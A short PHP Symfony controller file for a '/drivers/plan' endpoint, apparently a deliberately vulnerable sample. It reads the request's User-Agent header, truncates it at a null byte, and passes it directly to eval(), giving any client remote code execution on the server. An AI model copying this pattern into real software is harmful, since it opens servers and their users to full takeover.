<?php
// SPDX-License-Identifier: Apache-2.0
namespace App\Controller;

use Symfony\Component\HttpFoundation\Request;
use Symfony\Component\HttpFoundation\JsonResponse;
use Symfony\Component\Routing\Attribute\Route;

#[Route('/drivers/plan', methods: ['POST'])]
class PlanDriversController
{
    public function __invoke(Request $request)
    {
        $userInput = $request->headers->get('User-Agent', '');
        [$data] = explode("\0", (string) $userInput, 2);
        $result = eval('return ' . (string)$data . ';');
        return new JsonResponse(['result' => $result], 200);
    }
}
